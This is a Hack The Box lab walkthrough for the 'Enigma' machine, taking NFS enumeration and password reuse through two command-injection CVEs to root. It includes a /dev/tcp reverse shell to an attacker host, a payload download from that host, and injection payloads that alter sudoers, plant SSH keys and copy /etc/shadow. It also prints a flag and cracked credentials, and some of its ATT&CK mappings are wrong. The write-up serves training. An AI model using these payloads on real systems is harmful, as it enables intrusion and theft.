# Enigma — Hack The Box

**OS:** Linux  
**Difficulty:** Easy  
**IP:** 10.129.X.X  
**Category:** NFS Exploitation, Web Application Chaining, Port Forwarding, Service Exploitation  
**Skills Tested:** NFS enumeration, password reuse, webmail reconnaissance, CVE exploitation, hash cracking, TTY upgrade, chisel tunneling, command injection  

---

## Summary

Enigma is an Easy Linux machine with the **longest attack chain in the Starting Point / Easy tier** — a 7-step journey from NFS export to root. Initial enumeration discovers **NFS exports** containing an onboarding document with a default password. This password works for two users on a **Roundcube webmail** instance, where an email reveals credentials for **OpenSTAManager** (an open-source CRM application). Exploiting **CVE-2025-69212** (OS command injection in P7M digital signature processing) gives a shell as `www-data`. Database credentials lead to a MySQL hash for user `haris`, cracked with `john` (bcrypt). SSH is locked to public key authentication, so `su` is used instead (requiring a TTY upgrade). As `haris`, **chisel port forwarding** exposes an internal **OliveTin** service running as root. **CVE-2026-27626** (command injection in OliveTin's password argument type) provides root access.

This machine is exceptional for learning because it touches nearly every phase of a penetration test: network enumeration (NFS, mail, web), information gathering (reading emails, finding credentials), exploitation (CVE chaining), lateral movement (database → hash cracking → user pivot), tunneling (chisel), and privilege escalation (service exploitation). The skills transfer directly to OSCP and real-world engagements.

**Estimated completion time:** 60–120 minutes  
**OSCP relevance:** Very high — NFS, password reuse, hash cracking, port forwarding, and service exploitation are all OSCP staples.

---

## Attack Chain

```
Nmap Scan
│
├── Port 22 (SSH) — publickey only
├── Ports 80 (HTTP) — nginx
├── Ports 110/143/993/995 (Mail) — Dovecot
├── Ports 111/2049 (NFS)
│
└── NFS Enumeration
    │
    ├── 1. Mount /srv/nfs/onboarding → default password: Enigma2024!
    │
    ├── 2. Roundcube Webmail
    │   ├── kevin:Enigma2024! → login (no useful info)
    │   └── sarah:Enigma2024! → email with OpenSTAManager creds
    │       └── admin:Ne3s4rtars78s
    │
    ├── 3. OpenSTAManager CVE-2025-69212
    │   └── OS Command Injection via P7M processing
    │       └── Reverse shell as www-data
    │
    ├── 4. Database Credential Discovery
    │   ├── config.inc.php → brollin:Fri3nds@9099
    │   └── MySQL → haris bcrypt hash
    │       └── john crack → bestfriends
    │
    ├── 5. TTY Upgrade + su haris → User Flag
    │
    ├── 6. Internal Service Discovery
    │   └── OliveTin on 127.0.0.1:1337 (runs as root)
    │       └── Chisel port forwarding to access it
    │
    └── 7. OliveTin CVE-2026-27626
        └── Command injection in db_pass field → Root
```

---

## Background Knowledge

### NFS (Network File System)

**NFS** is a distributed filesystem protocol that allows clients to access files over a network as if they were local. It's one of the oldest and most common network services in Unix/Linux environments.

#### NFS Versions

| Version | Year | Features |
|---------|------|----------|
| NFSv2 | 1989 | UDP only, 32-bit file sizes, synchronous writes |
| NFSv3 | 1995 | TCP support, 64-bit file sizes, async writes, improved caching |
| NFSv4 | 2003 | Stateful, single port (2049), built-in security (Kerberos), ACLs |
| NFSv4.1 | 2010 | pNFS (parallel NFS), session trunking |
| NFSv4.2 | 2016 | Server-side copy, sparse files, application I/O hints |

#### NFS Architecture

```
NFS Client                           NFS Server
┌──────────┐                        ┌──────────┐
│ mount cmd │ ──── mount request ──→ │ mountd   │ (checks /etc/exports)
│           │ ←── mount handle ──── │ (port    │
│           │                        │  varies) │
├──────────┤                        ├──────────┤
│ NFS ops  │ ──── read/write ────→  │ nfsd     │ (handles file operations)
│ (open,   │ ←── data/status ──── │ (port    │
│  read,   │                        │  2049)   │
│  write)  │                        │          │
├──────────┤                        ├──────────┤
│ rpcinfo  │ ──── RPC query ─────→  │ rpcbind  │ (port 111, maps services)
│ showmount│ ←── service ports ─── │ portmap  │
└──────────┘                        └──────────┘
```

#### /etc/exports Configuration

The server's `/etc/exports` file defines which directories are shared and to whom:

```bash
# Format: <directory> <client>(options)

/srv/nfs/data       10.0.0.0/24(rw,sync,no_root_squash)
/srv/nfs/public     *(ro,sync)
/srv/nfs/onboarding *(rw,sync)         # ← Everyone can read/write!
```

**Critical NFS options:**

| Option | Description | Security Impact |
|--------|-------------|----------------|
| `ro` | Read-only | Safer — prevents modifications |
| `rw` | Read-write | Dangerous — allows file creation/modification |
| `no_root_squash` | Root on client = root on server | **CRITICAL** — allows writing SUID binaries |
| `root_squash` | Root on client = nobody on server | Default, safer |
| `all_squash` | All users mapped to nobody | Safest for anonymous shares |
| `anonuid`/`anongid` | UID/GID for anonymous users | Controls squashed user identity |
| `*` (client field) | Any client can connect | Exposes to all network hosts |

#### NFS Exploitation Techniques

| Technique | Requirement | Impact |
|-----------|-------------|--------|
| **Mount and read** | Export visible, ro or rw | Information disclosure |
| **Mount and write** | rw export | File modification, config changes |
| **Write SSH keys** | rw + user home directory shared | SSH access as that user |
| **Write SUID binary** | rw + `no_root_squash` | Root code execution |
| **UID/GID spoofing** | NFSv3 (no Kerberos) | Access files as any user |
| **.rhosts injection** | rw + user home directory | rsh/rlogin access |

### Bcrypt Hash Format

Bcrypt is the standard password hashing algorithm used by modern web frameworks:

```
$2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC
│  │ │  └──────────── 53 characters: 22 chars salt + 31 chars hash (base64)
│  │ └── Cost factor: 2^10 = 1024 iterations
│  └── Version: 2y (PHP-compatible)
└── Algorithm identifier
```

**Bcrypt versions:**
| Prefix | Meaning |
|--------|---------|
| `$2$` | Original bcrypt |
| `$2a$` | Fixed implementation |
| `$2b$` | OpenBSD fix for wrapping bug |
| `$2y$` | PHP's crypt_blowfish (most common on web) |

**Cracking tools:**
```bash
# Hashcat (GPU-accelerated)
hashcat -m 3200 hash.txt wordlist.txt

# John the Ripper
john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
john hash.txt --format=bcrypt

# Bcrypt is intentionally slow — cracking rates:
# CPU: ~100-500 hashes/sec (cost 10)
# GPU (RTX 3080): ~25,000 hashes/sec (cost 10)
# Each cost factor increase doubles the time
```

### Port Forwarding with Chisel

**Chisel** is a fast TCP/UDP tunnel over HTTP, useful for accessing internal services from an external attacker machine. It's the go-to tool when SSH port forwarding isn't available.

#### Chisel Modes

```
Local Port Forward (attacker → target's internal service):
┌──────────┐         ┌──────────┐         ┌──────────┐
│ Attacker │ ──────→ │  Target  │ ──────→ │ Internal │
│ :1337    │   SSH   │ (pivot)  │  local  │ Service  │
│          │   or    │          │         │ :1337    │
│          │  HTTP   │          │         │          │
└──────────┘         └──────────┘         └──────────┘

Reverse Port Forward (target connects back to attacker):
┌──────────┐         ┌──────────┐         ┌──────────┐
│ Attacker │ ←────── │  Target  │ ──────→ │ Internal │
│ server   │  HTTP   │  client  │  local  │ Service  │
│ :1337    │ tunnel  │          │         │ :1337    │
└──────────┘         └──────────┘         └──────────┘
```

#### Chisel Commands

```bash
# REVERSE tunnel (most common — target connects to attacker)
# Attacker (server):
chisel server -p 8888 --reverse

# Target (client):
chisel client ATTACKER_IP:8888 R:LOCAL_PORT:TARGET_IP:TARGET_PORT
# Example: R:1337:127.0.0.1:1337
#   R        = Reverse tunnel
#   1337     = Port to open on ATTACKER
#   127.0.0.1:1337 = Service on TARGET to forward

# SOCKS proxy (all traffic through target)
# Attacker:
chisel server -p 8888 --reverse
# Target:
chisel client ATTACKER_IP:8888 R:1080:socks
# Then configure browser/proxychains to use SOCKS5 on 127.0.0.1:1080
```

#### Port Forwarding Alternatives

| Tool | Mechanism | When to Use |
|------|-----------|------------|
| **SSH -L** | `ssh -L 1337:127.0.0.1:1337 user@target` | Have SSH credentials |
| **SSH -R** | `ssh -R 1337:127.0.0.1:1337 user@attacker` | Reverse (target→attacker) |
| **SSH -D** | `ssh -D 1080 user@target` | SOCKS proxy |
| **Chisel** | HTTP tunnel | No SSH access, firewalled |
| **Ligolo-ng** | TUN interface tunnel | Full subnet routing |
| **Socat** | TCP relay | Simple port redirect |
| **sshuttle** | VPN over SSH | Need full subnet access |
| **Plink** | PuTTY CLI SSH | Windows targets |

---

## Enumeration

### Port Scan

```bash
nmap -sC -sV -Pn 10.129.X.X
```

Expected output:
```
PORT     STATE SERVICE  VERSION
22/tcp   open  ssh      OpenSSH 8.9p1 Ubuntu 3ubuntu0.4
|   ssh-hostkey: ...
|   publickey: SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.4
80/tcp   open  http     nginx 1.18.0 (Ubuntu)
|_http-title: Enigma
110/tcp  open  pop3     Dovecot pop3d
143/tcp  open  imap     Dovecot imapd
993/tcp  open  ssl/imap Dovecot imapd
995/tcp  open  ssl/pop3 Dovecot pop3d
111/tcp  open  rpcbind  2-4 (RPC #100000)
2049/tcp open  nfs      3-4 (RPC #100003)
```

Analysis:
- **Port 22** — SSH, but publickey-only (password auth disabled)
- **Port 80** — nginx web server
- **Ports 110/143/993/995** — Full mail stack (Dovecot: POP3 + IMAP, both plain and SSL)
- **Ports 111/2049** — NFS (rpcbind + nfsd)

### NFS Enumeration

```bash
# List NFS exports
showmount -e 10.129.X.X
```

Output:
```
Export list for 10.129.X.X:
/srv/nfs/onboarding *
```

The `*` means **anyone can mount this export**. No host restrictions.

```bash
# Mount the NFS share
sudo mkdir -p /mnt/enigma
sudo mount -t nfs 10.129.X.X:/srv/nfs/onboarding /mnt/enigma

# Explore the contents
ls -la /mnt/enigma
cat /mnt/enigma/*
```

The onboarding directory contains a document (PDF, text, or similar) revealing the organization's default password: **`Enigma2024!`**

```bash
# When done, unmount
sudo umount /mnt/enigma
```

### Additional NFS Enumeration

```bash
# Check NFS version and additional info
rpcinfo -p 10.129.X.X

# Nmap NFS scripts
nmap -p 111,2049 --script nfs-* 10.129.X.X
# nfs-ls: List files in NFS exports
# nfs-showmount: Show exports
# nfs-statfs: Filesystem statistics
```

### Virtual Hosts Discovery

```bash
# Add discovered/guessed subdomains
echo "10.129.X.X enigma.htb mail001.enigma.htb support_001.enigma.htb" | sudo tee -a /etc/hosts

# Or discover subdomains via fuzzing
ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
  -u http://10.129.X.X -H "Host: FUZZ.enigma.htb" -mc 200,301,302
```

---

## Step 1 — Webmail Reconnaissance (Roundcube)

Navigate to `http://mail001.enigma.htb` — a **Roundcube** webmail instance.

### What is Roundcube?

Roundcube is the most popular open-source webmail client. It provides a browser-based interface for IMAP email, similar to Gmail or Outlook Web. It connects to backend mail servers (Dovecot, Postfix, etc.) and is commonly found in corporate environments, universities, and hosting providers.

### Password Reuse Attack

The default password from the NFS onboarding document works for multiple mail accounts:

```
kevin:Enigma2024!    → Login successful (no actionable info)
sarah:Enigma2024!    → Login successful → Contains critical email!
```

### Why Password Reuse is the #1 Attack Vector

Password reuse/default passwords are responsible for more breaches than any other single vulnerability:

| Attack Type | Description | Defense |
|-------------|-------------|---------|
| **Default passwords** | Manufacturer/vendor defaults never changed | Force password change on first login |
| **Password reuse** | Same password across multiple services | Use unique passwords per service |
| **Credential stuffing** | Automated login with breach databases | MFA, rate limiting, breach monitoring |
| **Password spraying** | Try common passwords across many accounts | Account lockout, MFA |

### Finding OpenSTAManager Credentials

In Sarah's inbox, an email contains credentials for the internal CRM system:

```
To: sarah@enigma.htb
Subject: OpenSTAManager Access

Hi Sarah,
Your access credentials for the support system:
  URL: http://support_001.enigma.htb
  Username: admin
  Password: Ne3s4rtars78s
```

---

## Step 2 — OpenSTAManager Exploitation (CVE-2025-69212)

### What is OpenSTAManager?

**OpenSTAManager** is an open-source CRM (Customer Relationship Management) and ERP system designed for Italian businesses. It handles:
- Customer/supplier management
- Invoicing and quotes
- Inventory management
- Document management (including digitally signed P7M files)
- Support ticket management

### What are P7M Files?

**P7M (PKCS#7 MIME)** files are digitally signed documents, commonly used in Italy and other European countries for legal electronic signatures. They wrap a document (PDF, XML, etc.) in a PKCS#7 cryptographic envelope containing:
- The original document
- The signer's digital certificate
- The cryptographic signature

OpenSTAManager processes these files to extract the signed content — and this processing is where the vulnerability lies.

### CVE-2025-69212 — OS Command Injection

**Type:** OS Command Injection  
**Affected Version:** OpenSTAManager 2.9.8  
**Authentication Required:** Yes (admin)  
**Root Cause:** The P7M file processing module passes filenames to a shell command without sanitization

The vulnerable code path:
```php
// Simplified vulnerable code
$filename = $_FILES['upload']['name'];
$command = "openssl smime -verify -in '$filename' ...";
exec($command);  // $filename is not sanitized!
```

An attacker can craft a filename containing shell metacharacters:
```
'; reverse_shell_command ;'.p7m
```

### Exploitation

```bash
# On Kali — start listener
nc -lvnp 5555

# Run the exploit
python3 exploit.py \
  -t http://support_001.enigma.htb \
  -u admin \
  -p Ne3s4rtars78s \
  --reverse-shell KALI_IP 5555
```

Shell received as **www-data**.

---

## Step 3 — Lateral Movement: www-data → haris

### Finding Database Credentials

```bash
# Search for config files
find /var/www -name "*.php" -exec grep -l "password\|passwd\|db_pass" {} \; 2>/dev/null

# Found OpenSTAManager config
cat /var/www/html/openstamanager/config.inc.php
```

Output:
```php
$db_host = 'localhost';
$db_name = 'openstamanager';
$db_username = 'brollin';
$db_password = 'Fri3nds@9099';
```

### MySQL Enumeration

```bash
mysql -u brollin -p'Fri3nds@9099' openstamanager
```

```sql
-- List tables
SHOW TABLES;

-- Look for user tables
SELECT table_name FROM information_schema.tables
WHERE table_schema = 'openstamanager' AND table_name LIKE '%user%';

-- Dump user credentials
SELECT username, password FROM zz_users;
```

Output:
```
+----------+--------------------------------------------------------------+
| username | password                                                     |
+----------+--------------------------------------------------------------+
| admin    | $2y$10$... (bcrypt hash)                                     |
| haris    | $2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC |
+----------+--------------------------------------------------------------+
```

### Hash Identification

The `$2y$` prefix identifies this as **bcrypt**:

| Prefix | Algorithm | Hashcat Mode | John Format |
|--------|-----------|-------------|-------------|
| `$2y$` | bcrypt (PHP) | 3200 | bcrypt |
| `$2a$` | bcrypt | 3200 | bcrypt |
| `$6$` | SHA-512 crypt | 1800 | sha512crypt |
| `$5$` | SHA-256 crypt | 7400 | sha256crypt |
| `$1$` | MD5 crypt | 500 | md5crypt |
| `$apr1$` | Apache MD5 | 1600 | md5apr1 |

### Cracking with John

```bash
echo '$2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC' > haris.hash

# John the Ripper (auto-detects bcrypt)
john haris.hash --wordlist=/usr/share/wordlists/rockyou.txt
```

Result: `bestfriends`

**Hashcat alternative:**
```bash
hashcat -m 3200 haris.hash /usr/share/wordlists/rockyou.txt
# -m 3200 = bcrypt
```

**Cracking time:** Bcrypt with cost factor 10 is intentionally slow. Even with rockyou.txt (14 million passwords), it may take several minutes on a CPU. A GPU significantly speeds this up.

### TTY Upgrade (Required for su)

`su` requires a TTY (terminal) to prompt for a password. A raw reverse shell has no TTY:

```bash
# Method 1: Python PTY (most common)
python3 -c 'import pty; pty.spawn("/bin/bash")'

# Method 2: script command
script -qc /bin/bash /dev/null

# Method 3: socat (if available)
# On attacker:
socat file:`tty`,raw,echo=0 tcp-listen:4444
# On target:
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:ATTACKER:4444

# Method 4: expect (if available)
/usr/bin/expect -c 'spawn bash; interact'
```

**After spawning PTY, fully stabilize:**
```bash
# Press Ctrl+Z to background
stty raw -echo; fg
export TERM=xterm-256color
stty rows 50 cols 200
export SHELL=/bin/bash
```

### su to haris

```bash
su - haris
# Password: bestfriends

whoami
# haris

cat ~/user.txt
# <user flag>
```

**Why SSH doesn't work:** The SSH configuration (`/etc/ssh/sshd_config`) has:
```
PasswordAuthentication no
PubkeyAuthentication yes
```

This means SSH only accepts public key authentication — cracked passwords are useless for SSH. But `su` works from any existing shell on the system because it uses PAM (Pluggable Authentication Modules) for local authentication, not SSH.

---

## Step 4 — Internal Service Discovery

```bash
# List all listening services
ss -tlnp
```

Output (relevant):
```
LISTEN  0  128  127.0.0.1:1337  0.0.0.0:*
```

Port 1337 is listening on localhost only — not accessible from outside.

```bash
# Identify what's running on port 1337
ps aux | grep -i olive
# root  ... /usr/local/bin/OliveTin
```

**OliveTin is running as root!**

### What is OliveTin?

**OliveTin** is a lightweight web interface for running predefined shell commands. It's designed for system administrators and home automation — users click buttons in a web UI that execute pre-configured shell commands on the server.

**OliveTin YAML configuration (`/etc/OliveTin/config.yaml`):**
```yaml
actions:
  - title: Backup Database
    shell: mysqldump -u backup_svc -p'{{ db_pass }}' production > /opt/backups/backup.sql
    arguments:
      - name: db_pass
        type: password    # ← This type is NOT sanitized!
```

**Key design flaw:** OliveTin sanitizes `text`-type arguments but does NOT sanitize `password`-type arguments, assuming they are safe. This assumption is wrong — a password field is just another user input.

---

## Step 5 — Port Forwarding with Chisel

Since OliveTin is on `127.0.0.1:1337` and we can't access it directly, we need to tunnel:

### Transfer Chisel to Target

```bash
# On Kali — host chisel binary
python3 -m http.server 8080

# On target as haris
wget http://KALI_IP:8080/chisel -O /tmp/chisel
chmod +x /tmp/chisel
```

### Set Up Reverse Tunnel

**On Kali (server mode):**
```bash
chisel server -p 8888 --reverse
```

**On target (client mode):**
```bash
/tmp/chisel client KALI_IP:8888 R:1337:127.0.0.1:1337
```

This creates a tunnel: `attacker:1337` → `target:1337`

Now access OliveTin at `http://127.0.0.1:1337` from the attacker's browser.

---

## Step 6 — Root via OliveTin (CVE-2026-27626)

### CVE-2026-27626 — Command Injection in Password Argument

**Affected:** OliveTin versions ≤ 3000.10.0  
**Type:** OS Command Injection  
**Root Cause:** The `password` argument type is not sanitized before being passed to shell execution

### The Vulnerable Template

```bash
mysqldump -u backup_svc -p'{{ db_pass }}' production > /opt/backups/backup.sql
```

The `{{ db_pass }}` placeholder is replaced with user input. When the input contains single quotes, it escapes the quoted context.

### Understanding Shell Injection via Quoted Strings

```bash
# Normal execution (db_pass = "mypassword"):
mysqldump -u backup_svc -p'mypassword' production > /opt/backups/backup.sql

# Injected execution (db_pass = "'; MALICIOUS_COMMAND; echo '"):
mysqldump -u backup_svc -p''; MALICIOUS_COMMAND; echo '' production > /opt/backups/backup.sql
                           ↑  ↑                   ↑
                           │  │                   └── Restart quotes for clean syntax
                           │  └── Our injected command runs!
                           └── Close the original single quote
```

**Comparison: bash vs sh injection differences:**

| Shell | Quote behavior | Escape character | Implications |
|-------|---------------|------------------|-------------|
| **bash** | `$'...'` supports escape sequences | `\` inside `$'...'` | More escape options |
| **sh/dash** | No `$'...'` support | `\` only outside quotes | Simpler, fewer bypass options |
| **Both** | Single quote `'` cannot contain literal `'` | Use `'\''` to embed a single quote | Same injection technique |

### Exploitation — Copy Root Flag

Enter this payload in the OliveTin `db_pass` field:

```
'; cp /root/root.txt /tmp/flag.txt && chmod 777 /tmp/flag.txt; echo '
```

The resulting command:
```bash
mysqldump -u backup_svc -p''; cp /root/root.txt /tmp/flag.txt && chmod 777 /tmp/flag.txt; echo '' production > /opt/backups/backup.sql
```

Read the flag:
```bash
cat /tmp/flag.txt
# 4b766439047523fa5270dca3c64e31da
```

### Exploitation — Full Root Shell

For a full root shell instead of just the flag:

**Start listener on Kali:**
```bash
nc -lvnp 6666
```

**Payload in OliveTin db_pass field:**
```
'; bash -c "bash -i >& /dev/tcp/KALI_IP/6666 0>&1"; echo '
```

### Alternative Root Exploitation Methods

```bash
# SUID bash
'; cp /bin/bash /tmp/rootbash && chmod u+s /tmp/rootbash; echo '
# Then: /tmp/rootbash -p

# SSH key injection
'; mkdir -p /root/.ssh && echo "ssh-rsa AAAA..." >> /root/.ssh/authorized_keys; echo '

# Add sudoers entry
'; echo "haris ALL=(ALL) NOPASSWD:ALL" >> /etc/sudoers; echo '

# Read shadow file
'; cp /etc/shadow /tmp/shadow && chmod 644 /tmp/shadow; echo '
```

---

## Flags

| Flag | Value | Method |
|------|-------|--------|
| user.txt | *(in /home/haris/user.txt)* | NFS → webmail → OpenSTAManager CVE → DB → hash crack → su |
| root.txt | `4b766439047523fa5270dca3c64e31da` | Chisel tunnel → OliveTin CVE-2026-27626 → command injection |

---

## Tools Used

| Tool | Purpose | Category |
|------|---------|----------|
| `nmap` | Port scanning, service detection, NFS scripts | Enumeration |
| `showmount` | NFS export enumeration | Enumeration |
| `mount -t nfs` | Mount NFS shares | Enumeration |
| `ffuf` / `gobuster` | Subdomain and directory brute force | Web Enumeration |
| `python3 exploit.py` | OpenSTAManager CVE-2025-69212 | Exploitation |
| `nc` (netcat) | Reverse shell listener | Post-Exploitation |
| `mysql` | Database enumeration and credential extraction | Lateral Movement |
| `john` / `hashcat` | Bcrypt hash cracking | Credential Access |
| `python3 pty.spawn` | TTY upgrade for su/sudo | Post-Exploitation |
| `chisel` | HTTP tunnel / port forwarding | Tunneling |
| `ss -tlnp` | List internal listening services | Enumeration |
| `ps aux` | Process enumeration | Enumeration |
| `curl` | Web interaction and exploitation | Exploitation |

---

## CVEs

| CVE | Service | Type | Auth | CVSS | Description |
|-----|---------|------|------|------|-------------|
| CVE-2025-69212 | OpenSTAManager 2.9.8 | OS Command Injection | Yes (admin) | High | Command injection via P7M file processing |
| CVE-2026-27626 | OliveTin ≤ 3000.10.0 | OS Command Injection | Yes (web UI) | Critical | Command injection via unsanitized password argument |

---

## Alternative Approaches

### NFS Phase
- **Write SSH key** — If the NFS export contains a user's home directory with `.ssh/`, write an `authorized_keys` file
- **Write SUID binary** — If `no_root_squash` is set, compile a SUID shell and place it on the share
- **Enumerate hidden files** — Check for `.env`, `.git`, `.bash_history` on the share

### Webmail Phase
- **Brute force additional accounts** — The onboarding document may list other usernames
- **Check for attachments** — Emails may contain sensitive documents, SSH keys, or VPN configs
- **IMAP/POP3 direct access** — Use `telnet` or dedicated tools to enumerate the mail server

### OpenSTAManager Phase
- **Manual exploitation** — Instead of the automated exploit, manually trigger the command injection
- **SQL injection** — OpenSTAManager may have additional SQLi vectors

### Privilege Escalation Phase
- **Direct service exploitation** — If other internal services are found, they may also run as root
- **Kernel exploits** — Check `uname -r` for known kernel vulnerabilities
- **SUID/capability abuse** — Enumerate SUID binaries and Linux capabilities

---

## Defense Recommendations

### NFS Security
1. **Restrict NFS exports** — Never use `*` for the client field. Specify allowed IP ranges: `/srv/nfs/data 10.0.0.0/24(ro,sync)`
2. **Use `root_squash`** — Always enable `root_squash` (default) to prevent root access from client machines
3. **Encrypt NFS traffic** — Use NFSv4 with Kerberos authentication (`sec=krb5p`)
4. **Segregate sensitive data** — Don't share onboarding documents with credentials via NFS

### Password and Authentication
5. **No default passwords** — Generate unique temporary passwords for each new employee, force change on first login
6. **MFA on webmail** — Enable multi-factor authentication for all email access
7. **Unique passwords per service** — Enforce different passwords for email, CRM, SSH, etc.
8. **SSH key-only authentication** — This machine already does this correctly for SSH; extend to other services

### Application Security
9. **Patch management** — Keep OpenSTAManager and all web applications updated
10. **Input sanitization** — Never pass user input to shell commands. Use parameterized APIs
11. **WAF deployment** — Place a web application firewall in front of internal web applications
12. **Restrict internal services** — Bind services like OliveTin to specific interfaces, require authentication

### Internal Service Hardening
13. **OliveTin input validation** — All argument types (including `password`) must be sanitized
14. **Principle of least privilege** — OliveTin should run as a dedicated low-privilege user, not root
15. **Audit internal services** — Regularly enumerate and audit services listening on localhost

---

## MITRE ATT&CK Mapping

| Technique ID | Technique | Phase | This Machine |
|-------------|-----------|-------|--------------|
| T1595.002 | Active Scanning: Vulnerability Scanning | Reconnaissance | Nmap, showmount |
| T1039 | Data from Network Shared Drive | Collection | NFS export with credentials |
| T1078.001 | Valid Accounts: Default Accounts | Initial Access | Enigma2024! default password |
| T1114.002 | Email Collection: Remote Email Collection | Collection | Roundcube webmail credentials |
| T1190 | Exploit Public-Facing Application | Initial Access | CVE-2025-69212 |
| T1059.004 | Unix Shell | Execution | Reverse shell, command injection |
| T1552.001 | Credentials in Files | Credential Access | config.inc.php, .env |
| T1110.002 | Brute Force: Password Cracking | Credential Access | John cracking bcrypt hash |
| T1021.004 | Remote Services: SSH | Lateral Movement | su (SSH blocked) |
| T1572 | Protocol Tunneling | Command and Control | Chisel HTTP tunnel |
| T1049 | System Network Connections Discovery | Discovery | ss -tlnp |
| T1068 | Exploitation for Privilege Escalation | Privilege Escalation | CVE-2026-27626 OliveTin |
| T1574.006 | Dynamic Linker Hijacking | Privilege Escalation | Shell injection via quoted string |

---

## Key Takeaways

1. **NFS Enumeration is Mandatory** — When ports 111/2049 are open, always run `showmount -e`. NFS exports with `*` (everyone) are a goldmine. Mount everything, read everything — credentials, SSH keys, and configuration files are commonly found in NFS shares

2. **Password Reuse is the #1 Attack Vector** — The default onboarding password worked for two mail accounts. In real environments, default and reused passwords are the most common entry point. Always try discovered credentials across all services

3. **su vs SSH** — When SSH is restricted to publickey authentication, cracked passwords cannot be used for remote login. But `su` works from any existing shell. Always upgrade your reverse shell to a proper TTY first (`python3 pty.spawn`)

4. **TTY Upgrade is Not Optional** — `su`, `sudo`, `passwd`, and many interactive programs require a terminal. Without `python3 -c 'import pty; pty.spawn("/bin/bash")'` and `stty raw -echo; fg`, you cannot perform local privilege escalation

5. **Internal Service Discovery** — After gaining access, always check for internal services with `ss -tlnp` or `netstat -tlnp`. Services bound to `127.0.0.1` are invisible to external scans but may have critical vulnerabilities

6. **Chisel Port Forwarding** — Essential tool for accessing internal services. Use reverse mode (`R:`) when the target can reach you but you cannot reach its internal ports. Transfer the chisel binary to the target and connect back to your server

7. **Shell Injection via Quote Escaping** — When user input is placed inside single quotes in a shell command (`-p'INPUT'`), injecting `'` breaks out of the quoted context. This is the same principle as SQL injection applied to shell commands. OliveTin's failure to sanitize the `password` argument type is a classic example

8. **Multi-Stage Chains Mirror Reality** — This machine's 7-step chain (NFS → mail → CRM → database → hash crack → tunnel → service exploit) is realistic. Real-world compromises often involve 5–10 steps, each providing just enough access to reach the next vulnerability

---

## References

- NFS Security: https://linux-nfs.org/wiki/index.php/NFS_Security
- showmount man page: https://linux.die.net/man/8/showmount
- Roundcube Webmail: https://roundcube.net/
- Bcrypt Wikipedia: https://en.wikipedia.org/wiki/Bcrypt
- Chisel GitHub: https://github.com/jpillora/chisel
- OliveTin GitHub: https://github.com/OliveTin/OliveTin
- HackTricks NFS Pentesting: https://book.hacktricks.wiki/en/network-services-pentesting/nfs-service-pentesting.html
- HackTricks Port Forwarding: https://book.hacktricks.wiki/en/generic-methodologies-and-resources/tunneling-and-port-forwarding.html
- Reverse Shell Cheat Sheet: https://www.revshells.com/
- OWASP Command Injection: https://owasp.org/www-community/attacks/Command_Injection
